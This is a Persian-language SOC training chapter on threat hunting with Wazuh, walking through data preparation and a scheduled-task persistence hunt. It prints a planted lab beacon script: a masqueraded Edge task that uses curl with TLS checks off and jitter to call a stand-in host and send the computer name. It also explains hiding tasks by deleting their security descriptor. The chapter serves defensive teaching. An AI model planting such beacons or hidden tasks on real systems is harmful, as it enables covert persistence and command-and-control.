| سطح اطمینان | بالا، متوسط یا پایین، با دلیل |
| ‏Act | ‏detection ساخته‌شده یا دلیل نساختن، ticket‌ها، تحویل به IR |
| ایده‌های بعدی | ‏hunt‌هایی که از این hunt زاده شدند |

‏metric‌های hunt :
تعداد hunt در ماه metric ضعیفی است؛ هر کسی می‌تواند ده hunt سطحی بزند.
‏metric‌های مفیدتر : تعداد detection تازه‌ای که از hunt آمده و در production مانده، تعداد gap داده‌ی بسته‌شده، و درصد تکنیک‌های اولویت‌دار که حداقل یک بار hunt شده‌اند. این به بحث metric مفید و نمایشی در L3-08 وصل است.

نکته‌ی محرمانگی : پوشه‌ی hunt داده‌ی خام دارد. command line، نام کاربر، مسیر فایل‌های شخصی. در مشتری، با همان قواعد evidence نگهش دار (L2-01) و بعد از پایان پروژه طبق قرارداد پاک کن.

### 2.12 از hunt به detection

هر hunt باید به این سؤال جواب بدهد : «چه چیزی از این hunt را می‌شود خودکار کرد؟»
چهار جواب ممکن است :

```mermaid
flowchart TB
  A["الگوی یافته‌شده"] --> B{"دقیق و کم‌حجم؟<br/>FP در 7 روز داده‌ی عقب‌رو"}
  B -->|"بله"| R["rule ‏real-time<br/>Wazuh یا Sigma"]
  B -->|"نه"| C{"به context یا آمار<br/>روی چند روز نیاز دارد؟"}
  C -->|"بله"| S["analytic زمان‌بندی‌شده<br/>اسکریپت یا query هفتگی، خروجی به SIEM"]
  C -->|"نه"| D{"برای triage و بررسی مفید است؟"}
  D -->|"بله"| V["dashboard یا saved search<br/>برای Tier 2"]
  D -->|"نه"| N["هیچ، با دلیل ثبت‌شده<br/>hunt دوره‌ای"]
```

معیار تصمیم :

- ‏precision : روی داده‌ی همان پنجره‌ی hunt اجرا کن. چند FP می‌دهد؟
- ‏volume : چند alert در روز؟ صف Tier 1 ظرفیت محدود دارد.
- پایداری : اگر مهاجم یک جزء را عوض کند (نام task، مسیر)، rule هنوز می‌گیرد؟ اگر نه، rule روی IOC است، نه رفتار.
- تست : rule بدون یک event مثبت که آن را fire کند، rule نیست. اینجا event مثبت همان داده‌ی hunt است.

‏rule ای که از hunt درمی‌آید باید ردپای hunt را با خودش داشته باشد : ID ‏hunt در توضیح rule، تا analyst بعدی بداند منطق از کجا آمده.
در این فصل rule‌ها در بازه‌ی 103100 تا 103199 هستند و group ‏`l301_hunt` دارند.
قالب کامل ADS و چرخه‌ی عمر detection در L3-02 است.

## 3. SOC in Action

سه hunt، هر کدام یکی از سه نوع PEAK.
هر سه روی یک پنجره‌ی داده‌ی 7 روزه اجرا می‌شوند : 2027-03-08 08:00 تا 2027-03-15 08:00.
اول داده را آماده و ثابت می‌کنیم، بعد داده‌ی تمرین را می‌کاریم، بعد شکار می‌کنیم.

### 3.1 توپولوژی

```mermaid
flowchart LR
  subgraph LAN["corp.internal : 10.10.10.0/24"]
    DC["DC01<br/>10.10.10.10<br/>DNS، zone ‏l301lab.test"]
    W1["WS01<br/>10.10.10.21<br/>agent 002"]
    W2["WS02<br/>10.10.10.22<br/>agent 004"]
    L["SRV-LNX01<br/>10.10.10.30<br/>اجرای hunt-stack.py"]
    ANL["ANL01<br/>10.10.10.40<br/>Zeek خام، beacon-hunt.py"]
    WZ["Wazuh<br/>10.10.10.50<br/>alerts و archives"]
    SO["so01<br/>10.10.10.60<br/>Zeek، Hunt"]
  end
  MT["MikroTik<br/>10.10.10.1 / 10.10.99.1"]
  K["Kali<br/>10.10.99.5<br/>L2-05-lab-sink.py https"]
  W1 & W2 & DC -->|"agent 1514"| WZ
  L -->|"9200، فقط از 10.10.10.30"| WZ
  W2 -->|"HTTPS هر 15 دقیقه"| MT --> K
  LAN -. "mirror" .-> SO
  SO -->|"scp، Zeek روزانه"| ANL
```

- ‏SRV-LNX01 تنها ماشینی است که ufw روی Wazuh به آن اجازه‌ی 9200 می‌دهد (L1-03 بخش 3.8). اسکریپت stacking از همین‌جا اجرا می‌شود.
- ‏ANL01 در L2-05 ساخته شد. اگر نداری، `L3-01-beacon-hunt.py` روی SRV-LNX01 هم اجرا می‌شود؛ فقط Python 3 لازم دارد.
- ‏Kali فقط sink است. هیچ ابزار حمله‌ای در این فصل از Kali اجرا نمی‌شود.

### 3.2 آماده‌سازی

#### 3.2.1 روشن کردن archives

دوشنبه 2027-03-08 08:00، روی wazuh با root. ثبت تغییر : CHG-2027-021.

```bash
cp -p /var/ossec/etc/ossec.conf /var/ossec/etc/ossec.conf.bak-20270308
sed -i 's|<logall_json>no</logall_json>|<logall_json>yes</logall_json>|' /var/ossec/etc/ossec.conf
grep -n '<logall' /var/ossec/etc/ossec.conf
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
```

- ‏`logall_json` : هر event، با یا بدون alert، در `/var/ossec/logs/archives/archives.json` نوشته می‌شود.
- ‏`logall` را روشن نکن. آن نسخه‌ی متنی است و برای indexer لازم نیست. فقط دیسک را دو برابر پر می‌کند.
- ‏`grep` باید `<logall>no</logall>` و `<logall_json>yes</logall_json>` را نشان دهد.

بعد Filebeat. در `/etc/filebeat/filebeat.yml` بلوک module ‏wazuh را پیدا کن :

```yaml
filebeat.modules:
  - module: wazuh
    alerts:
      enabled: true
    archives:
      enabled: true
```

```bash
systemctl restart filebeat
filebeat test output | tail -n 3
sleep 120; curl -sk -u admin "https://127.0.0.1:9200/_cat/indices/wazuh-archives-*?v&h=index,docs.count,store.size"
```

خروجی نمونه :

```text
index                           docs.count store.size
wazuh-archives-4.x-2027.03.08        41877     38.2mb
```

- یک index روزانه با نام `wazuh-archives-4.x-<yyyy.mm.dd>`.
- ‏`curl` ‏password ‏admin را می‌پرسد. آن را در خط فرمان ننویس؛ در history می‌ماند.
- اگر index نیامد : اول `filebeat test output`، بعد `tail -f /var/ossec/logs/archives/archives.json`. یک انجمن Wazuh گزارش داده که بعد از upgrade از 4.12 به 4.13، archives بی‌صدا index نمی‌شد تا وقتی `archives: enabled` دوباره true شد. بعد از هر upgrade همین را چک کن.

‏retention : policy ‏`L3-01-ism-archives-lab.json` این index‌ها را بعد از 21 روز پاک می‌کند.

```bash
curl -sk -u admin -X PUT 'https://127.0.0.1:9200/_plugins/_ism/policies/l301-archives-lab' \
  -H 'Content-Type: application/json' -d @/root/L3-01/L3-01-ism-archives-lab.json
curl -sk -u admin 'https://127.0.0.1:9200/_plugins/_ism/explain/wazuh-archives-*?pretty' | grep -E '"index"|policy_id'
```

- فایل یک `ism_template` دارد که policy را خودکار به index‌های تازه‌ی `wazuh-archives-*` می‌چسباند. برای index ای که قبل از ساخت policy درست شده، `explain` مقدار `null` می‌دهد؛ آن را با `_plugins/_ism/add/wazuh-archives-4.x-2027.03.08` دستی اضافه کن.
- چرا 21 روز : پنجره‌ی hunt 7 روز است، 7 روز برای تحلیل و 7 روز ذخیره. بیشتر نگه داشتن داده‌ی شخصی بدون دلیل، ریسک است.

‏index pattern در dashboard : منوی ☰، Dashboards Management، Index patterns، Create index pattern.
نام `wazuh-archives-*`، time field ‏`timestamp`. ‏`@timestamp` را انتخاب نکن؛ انجمن Wazuh همین را خطای رایج گزارش کرده.
نام دقیق منو در 4.14 را از حافظه نوشته‌ام (بخش 10.4).

نکته‌ی محرمانگی : از این لحظه هر command line هر کاربر روی indexer است. در مشتری، این تغییر را با مالک داده هماهنگ کن و در قرارداد hunt بنویس.

#### 3.2.2 اثبات آماده بودن داده

دوشنبه 2027-03-15 08:30، قبل از اولین hunt.
‏Wazuh dashboard، منوی ☰، Indexer management، Dev Tools :

```json
GET wazuh-archives-4.x-*/_search
{
  "size": 0,
  "query": { "range": { "timestamp": { "gte": "2027-03-08T08:00:00Z", "lt": "2027-03-15T08:00:00Z" } } },
  "aggs": {
    "host": {
      "terms": { "field": "agent.name", "size": 20 },
      "aggs": { "channel": { "terms": { "field": "data.win.system.channel", "size": 20 } } }
    }
  }
}
```

- ‏`size: 0` : فقط aggregation، هیچ سندی برنمی‌گردد.
- ‏`range` روی `timestamp` : زمان ورود event به Wazuh، به UTC. ‏`gte` شامل، `lt` بدون شامل.
- اگر نتیجه برای یک field خطای `illegal_argument_exception` داد، آن field در یکی از index‌ها text است. با `GET wazuh-archives-4.x-2027.03.08/_mapping/field/agent.name` چک کن. template ‏Wazuh رشته‌ها را keyword می‌کند، ولی یک گزارش انجمن mapping ناهمسان بین index‌های روزانه را در 4.14.3 نشان داده.

خلاصه‌ی پاسخ نمونه، به شکل جدول :

| ‏host | ‏Sysmon | ‏Security | ‏TaskScheduler | ‏PowerShell | جمع |
|---|---|---|---|---|---|
| DC01 | 61,204 | 148,930 | 3,377 | 1,906 | 215,417 |
| WS01 | 44,118 | 21,642 | 3,904 | 2,288 | 71,952 |
| WS02 | 49,871 | 19,077 | 6,281 | 1,417 | 76,646 |

- هر سه host هر چهار channel را دارند. یعنی agent.conf گروه `windows` کار می‌کند.
- ‏TaskScheduler روی WS02 حدود 2,400 تا بیشتر از WS01 است، با این‌که دو host هم‌نقش‌اند. هنوز نمی‌دانی چرا. یادداشت کن؛ در hunt 1 دوباره به آن می‌رسی.
- ‏SRV-LNX01 در این جدول نیست چون `data.win.system.channel` ندارد. لینوکس در این hunt‌ها نیست.

یک histogram ساعتی هم بگیر، تا سوراخ داده را ببینی :

```json
GET wazuh-archives-4.x-*/_search
{
  "size": 0,
  "query": { "bool": { "filter": [
    { "term": { "agent.name": "WS02" } },
    { "range": { "timestamp": { "gte": "2027-03-08T08:00:00Z", "lt": "2027-03-15T08:00:00Z" } } } ] } },
  "aggs": { "per_hour": { "date_histogram": { "field": "timestamp", "fixed_interval": "1h", "min_doc_count": 0 } } }
}
```

در پاسخ نمونه، فقط یک ساعت کم‌حجم است : 2027-03-12 03:00 با 212 event در برابر میانگین حدود 460.
علت در دفتر تغییرات lab است : 2027-03-12 از 03:00 تا 03:12، Proxmox host برای update ‏kernel همه‌ی VM‌ها را خاموش کرد.
این را در جدول data readiness هر hunt بنویس. اگر بعداً یک فاصله‌ی غیرعادی در beacon دیدی، علتش همین است.

#### 3.2.3 کاشتن داده‌ی تمرین

‏hunt بدون چیزی برای پیدا کردن، فقط تمرین query است.
‏`L3-01-Invoke-HuntSeed.ps1` چهار کار دارد :

| ‏Action | کجا | حساب | چه می‌کند |
|---|---|---|---|
| ‏DnsZone | DC01 | ‏CORP\t0.admin | ‏zone ‏`l301lab.test` و رکورد A ‏`cdn-sync.l301lab.test` به 10.10.99.5 با TTL 60 |
| ‏Noise | WS01 | ‏CORP\it.admin، elevated | ‏task ‏admin بی‌خطر `\CORP-IT\Weekly-Disk-Analysis` |
| ‏Plant | WS02 | ‏CORP\it.admin، elevated | ‏task ‏`MicrosoftEdgeUpdateTaskMachineHealth` با SYSTEM، هر 15 دقیقه، که یک `.cmd` را اجرا می‌کند |
| ‏Reveal و Remove | هر کدام | همان | چاپ ground truth، و پاک کردن همه چیز |

قاعده‌های ایمنی اسکریپت :

- فقط نام‌های زیر `l301lab.test` (TLD ‏`.test` رزروشده در RFC 6761).
- قبل از کاشتن، نام را از DC01 ‏resolve می‌کند و اگر به 10.10.99.0/24 نرسد، کار نمی‌کند.
- ‏payload ندارد. `.cmd` فقط یک GET به sink می‌فرستد و جواب را دور می‌ریزد. هیچ دستوری از شبکه اجرا نمی‌شود.
- اول snapshot : `pre_L301_20270310` با `L1-03-pve-snapshots.sh`.

روی Kali، sink ‏L2-05 را با یک certificate تازه اجرا کن :

```bash
mkdir -p ~/l301 && cd ~/l301
openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem -days 30 \
  -subj "/CN=cdn-sync.l301lab.test" -addext "subjectAltName=DNS:cdn-sync.l301lab.test"
sudo python3 ~/l205/L2-05-lab-sink.py https --cert cert.pem --key key.pem | tee ~/l301/sink.log
```

‏sink به `GET /v1/poll` یک JSON کوچک با اندازه‌ی ثابت جواب می‌دهد (L2-05). همین «اندازه‌ی ثابت» در hunt 3 دیده می‌شود.

روی DC01، WS01 و WS02، به ترتیب :

```powershell
# DC01، CORP\t0.admin
.\L3-01-Invoke-HuntSeed.ps1 -Action DnsZone
# WS01، CORP\it.admin، elevated، سه‌شنبه 2027-03-09
.\L3-01-Invoke-HuntSeed.ps1 -Action Noise
# WS02، CORP\it.admin، elevated، چهارشنبه 2027-03-10
.\L3-01-Invoke-HuntSeed.ps1 -Action Plant
```

تمرین کور : اگر نمی‌خواهی جواب را بدانی، از یک نفر دیگر بخواه Plant را با `-Blind` اجرا کند.
‏`-Blind` نام task، مسیر و فاصله را از سه گزینه تصادفی انتخاب می‌کند و ground truth را در `C:\ProgramData\L301Seed\truth.json` با ACL فقط Administrators می‌نویسد. بعد از hunt با `-Action Reveal` بخوان.
بقیه‌ی این فصل نسخه‌ی پیش‌فرض (بدون `-Blind`) را نشان می‌دهد.

ثبت در دفتر lab :

```text
2027-03-08 08:00  CHG-2027-021  archives on (logall_json, filebeat archives), ISM l301-archives-lab 21d
2027-03-09 10:40  CHG-2027-022  WS01 weekly disk analysis task (it.admin)   <- Noise, legitimate change
2027-03-10 09:12  LAB-SEED      WS02 hunt seed planted (not a change ticket; ground truth sealed)
2027-03-12 03:00  MAINT         Proxmox kernel update, all VMs off 03:00-03:12
```

### 3.3 Hunt 1 ‏(H-2027-001) : persistence با scheduled task از راه stacking

نوع PEAK : hypothesis-driven. time box : یک روز، دوشنبه 2027-03-15.

#### Prepare

موضوع : scheduled task رایج‌ترین persistence در گزارش‌های نفوذ ویندوزی است و L1-07 فقط چند الگوی مشخص آن را rule کرده.

تحقیق : task از چند راه ساخته می‌شود و هر راه ردپای متفاوتی دارد (L1-07 بخش 2.7) :

| راه ساخت | ‏process ‏schtasks.exe؟ | ‏4698 | ‏TaskScheduler 106 | فایل در `System32\Tasks` |
|---|---|---|---|---|
| ‏`schtasks.exe /create` | بله | بله | بله | بله |
| ‏`Register-ScheduledTask` | نه | بله | بله | بله |
| ‏COM ‏(Schedule.Service) از script یا macro | نه | بله | بله | بله |
| از راه دور با RPC یا pipe ‏atsvc | روی مبدأ شاید، روی مقصد نه | بله، روی مقصد | بله | بله |

یک ترفند مهاجم که junior نمی‌شناسد : task پنهان.
‏Microsoft در آوریل 2022 بدافزار Tarrask را گزارش کرد : مهاجم با دسترسی SYSTEM مقدار `SD` (security descriptor) را از کلید task در `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\<name>` پاک می‌کرد. task اجرا می‌شد ولی در `schtasks /query` و Task Scheduler و در نتیجه در `Get-ScheduledTask` دیده نمی‌شد.
پس inventory فقط از API کافی نیست. `L3-01-Get-TaskInventory.ps1` سه منبع را می‌خواند و مقایسه می‌کند : API، فایل‌های XML در `C:\Windows\System32\Tasks`، و کلیدهای `TaskCache\Tree` در registry.

فرضیه (ABLE) :

| جزء | مقدار |
|---|---|
| ‏Actor | هر مهاجم با admin محلی روی یک workstation |
| ‏Behavior | ‏T1053.005 ‏(Scheduled Task) برای persistence، احتمالاً با T1036.004 ‏(Masquerade Task or Service) |
| ‏Location | ‏WS01 و WS02 (peer group workstation). DC01 فقط برای مقایسه |
| ‏Evidence | ‏task ای با prevalence 1 در peer group، ثبت‌شده بعد از 2026-12-05، با action در مسیر قابل نوشتن یا script، یا task ای که در یکی از سه منبع inventory نیست |

جمله‌ی فرضیه : «اگر مهاجمی روی workstation‌ها با scheduled task ‏persistence ساخته باشد، task ای پیدا می‌شود که فقط روی یک workstation هست، بعد از ساخت lab ثبت شده، و action آن یک script یا binary خارج از مسیرهای Program Files و System32 است.»

‏scope و معیار پایان : همه‌ی task‌های prevalence 1 در peer group ‏verdict داشته باشند. history ‏4698 در پنجره بررسی شده باشد. هر ناهمخوانی بین سه منبع توضیح داشته باشد.

#### Execute، گام 1 : تاریخچه‌ی ساخت در Wazuh

‏Wazuh dashboard، Discover، index pattern ‏`wazuh-archives-*`، بازه‌ی 2027-03-08 08:00 تا 2027-03-15 08:00 :

```text
data.win.system.eventID:4698 and data.win.system.channel:"Security"
```

ستون‌ها : `agent.name`، `data.win.eventdata.taskName`، `data.win.eventdata.subjectUserName`، `timestamp`.

نتیجه‌ی نمونه، 7 hit :

| زمان | ‏host | ‏taskName | ‏subjectUserName |
|---|---|---|---|
| 2027-03-08 14:02:19 | WS01 | ‏`\OneDrive Reporting Task-S-1-5-21-...-1141` | m.ahmadi |
| 2027-03-09 06:31:55 | DC01 | ‏`\Microsoft\Windows\...` (task داخلی ویندوز) | DC01$ |
| 2027-03-09 10:40:12 | WS01 | ‏`\CORP-IT\Weekly-Disk-Analysis` | it.admin |
| 2027-03-10 09:12:47 | WS02 | ‏`\MicrosoftEdgeUpdateTaskMachineHealth` | it.admin |
| 2027-03-11 02:14:08 | WS01 | ‏`\Microsoft\Windows\...` (task داخلی ویندوز) | WS01$ |
| 2027-03-11 02:16:40 | WS02 | ‏`\Microsoft\Windows\...` (task داخلی ویندوز) | WS02$ |
| 2027-03-13 07:45:01 | WS02 | ‏`\OneDrive Reporting Task-S-1-5-21-...-1142` | s.rahimi |

- سه ردیف با حساب کامپیوتر (`WS01$`) کار خود ویندوز است، مثلاً بعد از یک cumulative update. نام دقیق‌شان را در نمونه نیاورده‌ام چون در هر build فرق دارد.
- دو ردیف OneDrive با حساب خود کاربر و نام شامل SID اوست. این الگوی عادی OneDrive per-user است.
- دو ردیف با `it.admin`. هر دو ساخت task توسط یک انسان است. این‌ها کاندیدند.

‏4698 ردیف WS02، خلاصه از سند archives (field‌های مهم) :

```json
{
  "timestamp": "2027-03-10T09:12:47.611+0000",
  "agent": { "id": "004", "name": "WS02" },
  "data": { "win": {
    "system": { "eventID": "4698", "channel": "Security", "computer": "WS02.corp.internal",
                "systemTime": "2027-03-10T09:12:47.5923170Z", "eventRecordID": "88412" },
    "eventdata": {
      "subjectUserSid": "S-1-5-21-1004336348-1177238915-682003330-1109",
      "subjectUserName": "it.admin", "subjectDomainName": "CORP", "subjectLogonId": "0x3e1f2a7",
      "taskName": "\\MicrosoftEdgeUpdateTaskMachineHealth",
      "taskContent": "<?xml version=\"1.0\" encoding=\"UTF-16\"?><Task version=\"1.2\" ...><RegistrationInfo><Date>2027-03-10T09:12:47</Date><Author>CORP\\it.admin</Author><URI>\\MicrosoftEdgeUpdateTaskMachineHealth</URI></RegistrationInfo><Triggers><TimeTrigger><Repetition><Interval>PT15M</Interval><StopAtDurationEnd>false</StopAtDurationEnd></Repetition><StartBoundary>2027-03-10T09:15:00</StartBoundary><Enabled>true</Enabled></TimeTrigger></Triggers><Principals><Principal id=\"Author\"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals><Settings>...<Hidden>false</Hidden>...</Settings><Actions Context=\"Author\"><Exec><Command>C:\\ProgramData\\Microsoft\\EdgeUpdate\\Health\\edgehealth.cmd</Command></Exec></Actions></Task>",
      "clientProcessId": "7312", "parentProcessId": "5520", "rpcCallClientLocality": "0", "fQDN": "WS02.corp.internal"
    }
  } }
}
```

‏field به field :

- ‏`subjectUserName` و `subjectLogonId` : چه کسی و در کدام logon session ساخته. ‏`0x3e1f2a7` را نگه دار؛ با آن به 4624 همان session ‏pivot می‌کنی.
- ‏`taskName` : در ریشه‌ی `\`، نه زیر `\Microsoft\`. task‌های واقعی Edge هم در ریشه‌اند، پس جای task به‌تنهایی چیزی ثابت نمی‌کند.
- ‏`Author` : یک انسان (`CORP\it.admin`). task‌های نصب‌کننده‌ی Edge با حساب نصب‌کننده یا SYSTEM ساخته می‌شوند، نه با یک admin در وسط هفته.
- ‏`Interval PT15M` بدون پایان : هر 15 دقیقه برای همیشه. برای یک task «health» زیاد است.
- ‏`UserId S-1-5-18` : SYSTEM. پس در session 0 اجرا می‌شود و هیچ پنجره‌ای به کاربر نشان نمی‌دهد.
- ‏`Command` : یک فایل `.cmd` در `C:\ProgramData`. پوشه‌ی ProgramData برای کاربر عادی هم قابل ساخت پوشه است. Edge هیچ `.cmd` ای به‌عنوان action ندارد.
- ‏`clientProcessId 7312` و `parentProcessId 5520` : PID سازنده و parent آن، طبق مستند Microsoft از Windows 10 1903 به بعد. در Sysmon 1 همان بازه، 7312 باید `schtasks.exe` باشد.
- ‏`rpcCallClientLocality` : معنی دقیقش را در مستند پیدا نکردم (همان یادداشت L1-07). از آن نتیجه نگیر.
- چرا L1-07 ‏rule ‏101725 روی این event نزد؟ regex آن `\\programdata\\` و `.cmd` را ندارد، و `cmd.exe` در `TaskContent` نیست. این همان gap است.

یک گام frequency روی اجرای task‌ها. Dev Tools :

```json
GET wazuh-archives-4.x-*/_search
{
  "size": 0,
  "query": { "bool": { "filter": [
    { "term": { "data.win.system.channel": "Microsoft-Windows-TaskScheduler/Operational" } },
    { "term": { "data.win.system.eventID": "200" } },
    { "terms": { "agent.name": ["WS01", "WS02"] } },
    { "range": { "timestamp": { "gte": "2027-03-08T08:00:00Z", "lt": "2027-03-15T08:00:00Z" } } } ] } },
  "aggs": { "host": { "terms": { "field": "agent.name" },
    "aggs": { "task": { "terms": { "field": "data.win.eventdata.taskName", "size": 15 } } } } }
}
```

- ‏event 200 یعنی «Action started». 201 پایان action با کد نتیجه است.
- نام field ‏`data.win.eventdata.taskName` برای TaskScheduler/Operational را در lab چک نکرده‌ام. Wazuh نام field‌های EventData را با حرف اول کوچک می‌سازد (L1-02)، و این event یک field به نام `TaskName` دارد؛ پس انتظار همین نام را دارم (بخش 10.4).

پاسخ نمونه، فقط ردیف‌هایی که با WS01 فرق دارند :

| ‏host | ‏taskName | اجرا در 7 روز |
|---|---|---|
| WS02 | ‏`\MicrosoftEdgeUpdateTaskMachineHealth` | 474 |
| WS01 | ‏`\CORP-IT\Weekly-Disk-Analysis` | 1 |

این همان اختلاف حدود 2,400 event در جدول بخش 3.2.2 است : هر اجرا حدود پنج event در TaskScheduler/Operational می‌سازد (100 شروع task، 129 ساخت process، 200 و 201 شروع و پایان action، 102 پایان task). 474 × 5 = 2,370.
یک task که در 5 روز 474 بار اجرا شده، از نظر volume پرتکرار است. از نظر prevalence یکتاست.

#### Execute، گام 2 : inventory زنده

‏4698 فقط چیزی را نشان می‌دهد که در پنجره ساخته شده. task ای که در دسامبر ساخته شده، این‌جا نیست.
برای وضعیت فعلی، inventory بگیر.

روی هر host (WS01، WS02، DC01)، در PowerShell ‏elevated :

```powershell
New-Item -ItemType Directory -Force C:\Hunt\H-2027-001 | Out-Null
.\L3-01-Get-TaskInventory.ps1 -OutCsv "C:\Hunt\H-2027-001\tasks-$env:COMPUTERNAME.csv"
Get-FileHash "C:\Hunt\H-2027-001\tasks-$env:COMPUTERNAME.csv" -Algorithm SHA256
```

- فقط می‌خواند. هیچ task ای را تغییر نمی‌دهد و اجرا نمی‌کند.
- ‏elevated لازم است : بدون آن، task‌های SYSTEM و کلیدهای TaskCache کامل خوانده نمی‌شوند و inventory بی‌صدا ناقص است.
- اگر WinRM در lab تو فعال است، از DC01 : `.\L3-01-Get-TaskInventory.ps1 -ComputerName WS01,WS02,DC01 -OutCsv C:\Hunt\H-2027-001\tasks-all.csv`. فعال بودن WinRM روی workstation‌های lab را هیچ فصل قبلی ثابت نکرده؛ اجرای محلی امن‌تر است.
- خود collection در Sysmon دیده می‌شود (`powershell.exe` با `-File`). زمان اجرا را در hunt record بنویس تا hunter بعدی آن را با مهاجم اشتباه نگیرد.

‏CSV‌ها را به SRV-LNX01 ببر و hash را دوباره چک کن :

```powershell
scp C:\Hunt\H-2027-001\tasks-WS02.csv analyst@10.10.10.30:/cases/hunt/H-2027-001/
```

```bash
cd /cases/hunt/H-2027-001 && sha256sum tasks-*.csv && chmod a-w tasks-*.csv
```

ستون‌های CSV :

| ستون | معنی |
|---|---|
| ‏Host، TaskPath، TaskName | شناسه |
| ‏InApi، InFile، InReg | ‏task در کدام منبع پیدا شد. سه True یعنی سازگار |
| ‏SdPresent | مقدار `SD` در کلید Tree هست؟ ‏False یعنی الگوی Tarrask |
| ‏State، Hidden | وضعیت و پرچم Hidden در XML |
| ‏RunAs، RunLevel | ‏principal و سطح |
| ‏Author، RegDate | از RegistrationInfo. قابل جعل است |
| ‏FileCreatedUtc | زمان ساخت فایل XML در `System32\Tasks`. سخت‌تر جعل می‌شود، ولی ممکن است |
| ‏Execute، Arguments، ComHandler | ‏action |
| ‏Repeat | کوتاه‌ترین Repetition Interval |
| ‏ExecSigner | امضای فایل action، یا `(script)`، `(file missing)`، `UNSIGNED/...` |

#### Execute، گام 3 : stacking

روی SRV-LNX01 :

```bash
python3 /cases/tools/L3-01-hunt-stack.py tasks \
  --csv /cases/hunt/H-2027-001/tasks-*.csv \
  --peer-group workstations=WS01,WS02 --peer-group servers=DC01 \
  --since 2026-12-05 --max-prevalence 1 > /cases/hunt/H-2027-001/stack-tasks.txt
```

- ‏`tasks` : حالت CSV ‏inventory. حالت دیگر `pairs` و `field` روی indexer است.
- ‏`--peer-group` : هر گروه جدا stack می‌شود. prevalence یعنی «در چند host از همین گروه».
- ‏`--since` : ستون `new` را علامت می‌زند اگر `FileCreatedUtc` بعد از این تاریخ باشد. baseline زمانی بخش 2.9.
- ‏`--max-prevalence 1` : فقط دم.
- ‏normalization ‏action : حروف کوچک، SID، GUID، نسخه، نام کاربر در `C:\Users\<name>`. فهرست کامل با `--show-rules`.

خروجی نمونه :

```text
group workstations: hosts=2 tasks=389 unique_actions=201 tail(prev<=1)=6
prev host  task                                                    action_norm                                                         runas      author          created_utc          repeat  flags
1    WS02  \MicrosoftEdgeUpdateTaskMachineHealth                   c:\programdata\microsoft\edgeupdate\health\edgehealth.cmd          S-1-5-18   CORP\it.admin   2027-03-10T09:12:47  PT15M   new,script,programdata,vendor-name,human-author,frequent
1    WS01  \CORP-IT\Weekly-Disk-Analysis                           c:\windows\system32\defrag.exe c: /a                               S-1-5-18   CORP\it.admin   2027-03-09T10:40:12  -       new,human-author
1    WS01  \Microsoft\Windows\Workplace Join\Automatic-Device-Join  %systemroot%\system32\dsregcmd.exe $(arg0) $(arg1) $(arg2)          S-1-5-18   Microsoft       2026-11-20T03:11:42  -       state-diff
1    WS02  \Microsoft\Windows\Workplace Join\Automatic-Device-Join  %systemroot%\system32\dsregcmd.exe $(arg0) $(arg1) $(arg2)          S-1-5-18   Microsoft       2026-11-20T03:12:05  -       state-diff
1    WS01  \Microsoft\Windows\UpdateOrchestrator\...               (com handler)                                                       S-1-5-18   -               2027-03-11T02:14:08  -       new,com
1    WS02  \Microsoft\Windows\UpdateOrchestrator\...               (com handler)                                                       S-1-5-18   -               2027-03-11T02:16:40  -       new,com
source mismatches (InApi/InFile/InReg not all True): 0
SD missing (Tarrask pattern): 0
group servers: hosts=1 tasks=187  -> single-host group, prevalence is meaningless; use 'new' and flags only
```

خواندن خروجی :

- ردیف اول همه‌ی پرچم‌ها را دارد : تازه، script، ProgramData، نام شبیه vendor، نویسنده‌ی انسانی، تکرار کمتر از 30 دقیقه.
- ردیف دوم تازه و انسانی است ولی binary امضاشده‌ی ویندوز با argument بی‌خطر است.
- ردیف‌های Workplace Join روی هر دو host هستند، پس چرا prevalence 1؟ پرچم `state-diff` : روی یکی Disabled و روی دیگری Ready است، و اسکریپت State را جزو کلید stack کرده. این یک تصمیم normalization است که این‌جا نویز ساخت. با `--ignore-state` دوباره اجرا کن تا حذف شوند.
- دو ردیف UpdateOrchestrator همان 4698‌های حساب کامپیوتر در گام 1 هستند. نام کامل در هر build فرق دارد. نام دقیق را در نمونه حذف کرده‌ام.
- هیچ ناهمخوانی بین سه منبع نیست و هیچ `SD` ای حذف نشده. یعنی task پنهان در این lab نیست، **به شرط** این‌که اسکریپت روی هر سه host با دسترسی کامل اجرا شده باشد.
- گروه servers فقط یک host دارد. prevalence برایش بی‌معنی است. فقط پرچم‌ها را بخوان و DC01 را با baseline زمانی بررسی کن.

#### Execute، گام 4 : پالایش و pivot

دو کاندید داری. برای هر کدام سه سؤال :

1. محتوای action چیست؟
2. چه کسی، از کجا ساخت؟
3. آیا change ticket یا مالک تجاری دارد؟

کاندید WS01، `\CORP-IT\Weekly-Disk-Analysis` :

- ‏action : `defrag.exe C: /A`، فقط تحلیل، هفتگی، یکشنبه 02:00.
- سازنده : it.admin، 2027-03-09 10:40.
- ‏change : CHG-2027-022 دقیقاً همین را می‌گوید.
- ‏verdict : benign. یک یادداشت hygiene : task توسط حساب شخصی admin ساخته شده، نه با GPO. اگر it.admin سازمان را ترک کند، task بی‌صاحب می‌ماند.

کاندید WS02، `\MicrosoftEdgeUpdateTaskMachineHealth` :

محتوای فایل، روی WS02 در PowerShell ‏elevated، فقط خواندن :

```powershell
$f = 'C:\ProgramData\Microsoft\EdgeUpdate\Health\edgehealth.cmd'
Get-Item $f | Format-List FullName, Length, CreationTimeUtc, LastWriteTimeUtc
(Get-Acl $f).Owner
Get-FileHash $f -Algorithm SHA256
Get-Content $f
```

خروجی نمونه :

```text
FullName         : C:\ProgramData\Microsoft\EdgeUpdate\Health\edgehealth.cmd
Length           : 219
CreationTimeUtc  : 3/10/2027 9:12:46 AM
LastWriteTimeUtc : 3/10/2027 9:12:46 AM
BUILTIN\Administrators
Algorithm Hash                                                             Path
SHA256    4F0A9C1E7B3D52A8E6C1F09D3B7A2E5C8D1F4A6B9C0E3D7F2A5B8C1E4D7F0A3B ...
@echo off
set /a d=%random% %% 120 + 1
ping -n %d% 127.0.0.1 >nul
curl.exe -sk -A "Microsoft-Delivery-Optimization/10.0" -o nul --max-time 15 https://cdn-sync.l301lab.test/v1/poll?id=%COMPUTERNAME%
```

- ‏`ping -n %d%` : یک «sleep» تصادفی بین 0 تا 119 ثانیه. همان jitter.
- ‏`curl.exe -k` : اعتبارسنجی TLS خاموش. هیچ نرم‌افزار واقعی Microsoft این کار را نمی‌کند.
